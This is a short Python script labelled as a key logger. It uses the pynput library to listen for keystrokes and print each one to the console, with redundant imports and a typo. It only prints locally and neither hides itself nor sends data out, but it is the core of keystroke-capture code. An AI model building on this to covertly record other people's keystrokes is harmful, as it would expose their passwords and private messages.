#key logger 
import time
from pynput import keyboard 
from pynput import keyboard 
from pynput import keyboard 

def press(key):
    print("key preessed :",key)
with keyboard.Listener(on_press=press) as listener:
    listener.join()